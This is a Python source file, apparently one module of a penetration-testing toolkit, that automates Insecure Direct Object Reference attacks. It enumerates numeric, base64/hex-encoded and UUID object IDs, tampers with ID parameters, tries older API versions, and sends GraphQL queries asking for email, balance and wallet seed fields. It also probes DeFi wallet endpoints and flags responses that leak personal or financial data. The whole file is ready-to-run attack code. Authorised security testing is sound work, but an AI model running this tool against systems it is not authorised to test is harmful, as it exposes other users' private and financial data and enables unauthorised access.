#!/usr/bin/env python3
"""
idor.py - IDOR (Insecure Direct Object Reference) Attack Module

Covers:
- Numeric ID enumeration (sequential, random)
- UUID/GUID prediction
- Horizontal privilege escalation (user A accessing user B's data)
- Vertical privilege escalation (user → admin resources)
- Encoded ID bypass (base64, hex, hash)
- API versioning IDOR (v1 bypasses v2 auth)
- GraphQL IDOR
- DeFi: wallet/account ID enumeration
"""

import requests
import re
import json
import base64
import sys
import itertools
from urllib.parse import urljoin, urlparse, urlencode
from typing import List, Dict, Tuple, Optional

try:
    from modules._differential import probe_reachable, unreachable_report
except ImportError:  # direct execution from modules/
    from _differential import probe_reachable, unreachable_report

requests.packages.urllib3.disable_warnings()

FINDINGS = []

def finding(severity, title, url, detail, evidence=""):
    f = {
        "module": "idor",
        "severity": severity,
        "title": title,
        "url": url,
        "detail": detail,
        "evidence": evidence[:500]
    }
    FINDINGS.append(f)
    color = {"CRITICAL": "\033[1;31m", "HIGH": "\033[0;31m", "MEDIUM": "\033[0;33m"}.get(severity, "")
    print(f"{color}[{severity}]\033[0m {title}")
    print(f"   {url}")
    if evidence:
        print(f"   {evidence[:150]}")


# ─────────────────────────────────────────────────────────
# Numeric ID Enumeration
# ─────────────────────────────────────────────────────────

def enumerate_numeric_ids(endpoint_template: str, id_range: range,
                          session: requests.Session, expected_code: int = 200,
                          baseline_id: int = None):
    """
    Enumerate IDs in a URL template like /api/users/{id}/profile
    endpoint_template: use {id} as placeholder
    """
    print(f"\033[1;35m[*] IDOR numeric enum: {endpoint_template}\033[0m")
    baseline_len = 0
    baseline_body = ""

    if baseline_id:
        url = endpoint_template.replace("{id}", str(baseline_id))
        try:
            r = session.get(url, verify=False, timeout=10)
            baseline_len = len(r.text)
            baseline_body = r.text
        except Exception:
            pass

    for id_val in id_range:
        url = endpoint_template.replace("{id}", str(id_val))
        try:
            r = session.get(url, verify=False, timeout=8)
            if r.status_code == expected_code:
                body = r.text
                # Compare to baseline — different content = different user's data
                if baseline_body and body != baseline_body and abs(len(body) - baseline_len) > 20:
                    # Check for PII
                    pii_found = any(p in body.lower() for p in [
                        "email", "phone", "address", "ssn", "credit", "password",
                        "token", "secret", "private", "wallet", "balance"
                    ])
                    sev = "HIGH" if pii_found else "MEDIUM"
                    finding(sev, f"IDOR: accessed object ID {id_val}",
                            url, f"ID {id_val} returned data different from baseline",
                            body[:300])
        except Exception:
            pass


# ─────────────────────────────────────────────────────────
# Horizontal Privilege Escalation
# ─────────────────────────────────────────────────────────

def test_horizontal_privesc(user_a_session: requests.Session,
                             user_b_session: requests.Session,
                             endpoints: List[str]):
    """
    Given two sessions (user A's token and user B's token),
    test if user A can access user B's resources.
    """
    print("\033[1;35m[*] Horizontal privilege escalation test\033[0m")

    for endpoint in endpoints:
        # Get user B's resources
        try:
            rb = user_b_session.get(endpoint, verify=False, timeout=10)
            if rb.status_code != 200:
                continue
            b_data = rb.text

            # Try to access with user A's session
            ra = user_a_session.get(endpoint, verify=False, timeout=10)
            if ra.status_code == 200:
                if ra.text == b_data or len(ra.text) > 50:
                    finding("HIGH", "Horizontal IDOR: user A accessed user B's endpoint",
                            endpoint, "Same response body for different user sessions",
                            ra.text[:300])
        except Exception:
            pass


# ─────────────────────────────────────────────────────────
# Encoded ID Detection & Bypass
# ─────────────────────────────────────────────────────────

def decode_id(id_str: str) -> Optional[Tuple[str, int]]:
    """Try to decode an encoded ID, return (encoding_type, int_value)."""
    # Base64
    try:
        decoded = base64.b64decode(id_str + "==").decode()
        if decoded.isdigit():
            return ("base64", int(decoded))
    except Exception:
        pass

    # Hex
    try:
        val = int(id_str, 16)
        if val < 10**12:
            return ("hex", val)
    except Exception:
        pass

    return None


def test_encoded_id_idor(endpoint_template: str, known_id: str,
                          session: requests.Session, num_tests: int = 20):
    """Detect encoded IDs and test neighboring values."""
    result = decode_id(known_id)
    if not result:
        return

    enc_type, int_val = result
    print(f"\033[1;35m[*] Encoded IDOR ({enc_type}) on {endpoint_template}\033[0m")

    for delta in range(1, num_tests + 1):
        for test_val in [int_val + delta, int_val - delta]:
            if test_val < 1:
                continue
            if enc_type == "base64":
                new_id = base64.b64encode(str(test_val).encode()).decode().rstrip("=")
            elif enc_type == "hex":
                new_id = hex(test_val)[2:]
            else:
                new_id = str(test_val)

            url = endpoint_template.replace("{id}", new_id)
            try:
                r = session.get(url, verify=False, timeout=8)
                if r.status_code == 200 and len(r.text) > 20:
                    finding("HIGH", f"IDOR via {enc_type}-encoded ID",
                            url, f"ID {known_id} → {new_id} ({test_val})", r.text[:300])
            except Exception:
                pass


# ─────────────────────────────────────────────────────────
# API Version Downgrade IDOR
# ─────────────────────────────────────────────────────────

def test_api_version_idor(url: str, session: requests.Session):
    """Test if older API versions bypass newer auth controls."""
    parsed = urlparse(url)
    path = parsed.path

    # Detect version in path
    version_match = re.search(r'/(v\d+|api/v\d+)/', path)
    if not version_match:
        return

    current_v = version_match.group(1)
    print(f"\033[1;35m[*] API version IDOR test on {url}\033[0m")

    for v in ["v1", "v2", "v3", "v0", "v1.0", "v2.0"]:
        if v == current_v:
            continue
        new_path = path.replace(f"/{current_v}/", f"/{v}/")
        new_url = url.replace(path, new_path)
        try:
            r = session.get(new_url, verify=False, timeout=8)
            if r.status_code == 200:
                finding("MEDIUM", f"API version downgrade: {current_v} → {v}",
                        new_url, f"Old version {v} still accessible", r.text[:200])
        except Exception:
            pass


# ─────────────────────────────────────────────────────────
# GraphQL IDOR
# ─────────────────────────────────────────────────────────

GRAPHQL_PATHS = ["/graphql", "/api/graphql", "/gql", "/query", "/v1/graphql"]

GRAPHQL_IDOR_QUERIES = [
    '{"query": "{ user(id: %d) { id email username phone } }"}',
    '{"query": "{ order(id: %d) { id total items user { email } } }"}',
    '{"query": "{ account(id: %d) { balance address privateData } }"}',
    '{"query": "{ transaction(id: %d) { amount from to hash } }"}',
    '{"query": "{ wallet(id: %d) { address balance seed } }"}',
]

def test_graphql_idor(base_url: str, session: requests.Session, id_range: range = range(1, 10)):
    """Test GraphQL endpoints for IDOR."""
    for path in GRAPHQL_PATHS:
        gql_url = urljoin(base_url, path)
        try:
            r = session.get(gql_url, verify=False, timeout=5)
            if r.status_code not in [200, 400, 405]:
                continue
        except Exception:
            continue

        print(f"\033[1;35m[*] GraphQL IDOR on {gql_url}\033[0m")
        for query_tmpl in GRAPHQL_IDOR_QUERIES:
            for id_val in id_range:
                query = query_tmpl % id_val
                try:
                    r = session.post(gql_url, data=query,
                                     headers={"Content-Type": "application/json"},
                                     verify=False, timeout=10)
                    body = r.text
                    if '"data"' in body and "null" not in body:
                        # Check for sensitive fields
                        if any(f in body.lower() for f in ["email", "balance", "address", "phone", "seed"]):
                            finding("HIGH", f"GraphQL IDOR: exposed object id={id_val}",
                                    gql_url, query[:100], body[:300])
                except Exception:
                    pass


# ─────────────────────────────────────────────────────────
# DeFi-Specific: Wallet / Account Enumeration
# ─────────────────────────────────────────────────────────

DEFI_ENDPOINT_PATTERNS = [
    "/api/wallet/{id}",
    "/api/account/{id}",
    "/api/portfolio/{id}",
    "/api/positions/{id}",
    "/api/orders/{id}",
    "/api/transactions/{id}",
    "/api/user/{id}/balance",
    "/api/v1/users/{id}",
]

def test_defi_idor(base_url: str, session: requests.Session, known_id: int = 1):
    """Test DeFi-specific IDOR patterns."""
    print(f"\033[1;35m[*] DeFi IDOR enumeration on {base_url}\033[0m")
    for pattern in DEFI_ENDPOINT_PATTERNS:
        for test_id in range(max(1, known_id - 3), known_id + 10):
            url = urljoin(base_url, pattern.replace("{id}", str(test_id)))
            try:
                r = session.get(url, verify=False, timeout=8)
                if r.status_code == 200:
                    body = r.text
                    defi_fields = ["balance", "wallet", "address", "portfolio",
                                   "position", "collateral", "token", "amount"]
                    if any(f in body.lower() for f in defi_fields):
                        finding("HIGH", f"DeFi IDOR: {pattern.replace('{id}', str(test_id))}",
                                url, f"Sensitive DeFi data at ID {test_id}", body[:300])
            except Exception:
                pass


# ─────────────────────────────────────────────────────────
# Parameter Tampering (query/body params that hold IDs)
# ─────────────────────────────────────────────────────────

COMMON_ID_PARAMS = [
    "user_id", "userId", "account_id", "accountId",
    "order_id", "orderId", "id", "uid", "pid",
    "customer_id", "customerId", "owner_id",
    "wallet_id", "walletId", "tenant_id", "tenantId",
    "org_id", "organization_id", "team_id", "project_id",
    "workspace_id", "invoice_id", "payment_id", "transaction_id",
    "file_id", "document_id", "bucket_id", "device_id",
    "session_id", "message_id", "ticket_id", "card_id",
    "subscription_id", "member_id", "role_id", "group_id",
    "resource_id", "object_id", "item_id", "product_id",
    "store_id", "merchant_id", "patient_id", "employee_id",
    "post_id", "comment_id", "thread_id",
]

def test_param_idor(base_url: str, session: requests.Session,
                    own_id: int = 1, test_range: int = 3):
    """Replace known ID params with other users' IDs, with differential
    suppression.

    The pre-differential version fired on ANY 200 with body > 50 bytes,
    which on an SPA (returns 200 for every path) means every
    (param, id) pair produces a finding. The differential sends the same
    param with an id that cannot exist (99999999); if the responses
    match, the SPA is catching both URLs, not serving distinct objects.
    """
    from modules._differential import differential_probe

    print(f"\033[1;35m[*] Parameter IDOR on {base_url}\033[0m")
    for param in COMMON_ID_PARAMS[:12]:
        for test_id in range(max(1, own_id - 2), own_id + test_range):
            if test_id == own_id:
                continue
            injected = f"{base_url}?{param}={test_id}"
            control  = f"{base_url}?{param}=99999999"
            diff = differential_probe(session, injected, control,
                                      tokens_to_strip=(str(test_id),))
            if diff is None:
                continue
            inj_body, ctl_body, delta = diff
            finding("MEDIUM", f"Potential IDOR via param {param}={test_id}",
                    injected,
                    f"delta={delta} vs control id=99999999",
                    inj_body[:200])



def test_path_idor(base_url: str, session: requests.Session, own_id: int = 1):
    """Vary a numeric path segment (e.g. /api/Users/26) and compare to a
    non-existent control. Catches path-style IDOR that query-param tests miss."""
    from urllib.parse import urlparse, urlunparse
    from modules._differential import differential_probe
    parsed = urlparse(base_url)
    segs = parsed.path.split("/")
    idxs = [i for i, x in enumerate(segs) if x.isdigit()][:3]
    if not idxs:
        return
    print(f"\033[1;35m[*] Path IDOR on {base_url}\033[0m")
    for idx in idxs:
        for tid in range(max(1, own_id - 2), own_id + 3):
            if tid == own_id:
                continue
            inj = list(segs); inj[idx] = str(tid)
            ctl = list(segs); ctl[idx] = "99999999"
            injected = urlunparse(parsed._replace(path="/".join(inj)))
            control = urlunparse(parsed._replace(path="/".join(ctl)))
            diff = differential_probe(session, injected, control,
                                      tokens_to_strip=(str(tid),))
            if diff:
                body, _, delta = diff
                finding("MEDIUM", f"Path IDOR: id={tid}", injected,
                        f"delta={delta} vs control id=99999999", body[:200])


def test_uuid_path_idor(base_url: str, session: requests.Session):
    """Replace a UUID path segment and compare to a random control."""
    import uuid as _uuid
    from urllib.parse import urlparse, urlunparse
    from modules._differential import differential_probe
    parsed = urlparse(base_url)
    segs = parsed.path.split("/")
    idx = next((i for i, x in enumerate(segs)
                if re.fullmatch(r"[0-9a-fA-F-]{16,36}", x)), None)
    if idx is None:
        return
    for _ in range(2):
        tid = str(_uuid.uuid4())
        inj = list(segs); inj[idx] = tid
        ctl = list(segs); ctl[idx] = str(_uuid.uuid4())
        injected = urlunparse(parsed._replace(path="/".join(inj)))
        control = urlunparse(parsed._replace(path="/".join(ctl)))
        diff = differential_probe(session, injected, control)
        if diff:
            body, _, delta = diff
            finding("MEDIUM", "UUID path IDOR", injected,
                    f"delta={delta} vs random UUID control", body[:200])
            break

# ─────────────────────────────────────────────────────────
# Main runner
# ─────────────────────────────────────────────────────────

def run(targets: List[str], auth_token: str = None, own_id: int = 1):
    session = requests.Session()
    session.headers.update({"User-Agent": "Mozilla/5.0 (Pentest; RedTeam/1.0)"})
    if auth_token:
        session.headers["Authorization"] = f"Bearer {auth_token}"

    for target in targets:
        ok, reason = probe_reachable(session, target)
        if not ok:
            unreachable_report(__name__, target, reason)
            continue

        print(f"\n\033[1;35m[*] IDOR → {target}\033[0m")
        test_param_idor(target, session, own_id=own_id)
        test_path_idor(target, session, own_id=own_id)
        test_uuid_path_idor(target, session)
        test_api_version_idor(target, session)
        test_graphql_idor(target, session)
        test_defi_idor(target, session, known_id=own_id)

        # Numeric enumeration on common patterns
        for pattern in ["/api/users/{id}", "/api/Users/{id}", "/api/v1/users/{id}",
                        "/api/account/{id}", "/user/{id}", "/rest/basket/{id}"]:
            full_tmpl = urljoin(target, pattern)
            enumerate_numeric_ids(full_tmpl, range(max(1, own_id - 2), own_id + 10),
                                  session, baseline_id=own_id)

    return FINDINGS


if __name__ == "__main__":
    targets = sys.argv[1:] or ["http://localhost:8080"]
    results = run(targets)
    print(f"\n[+] {len(results)} findings")
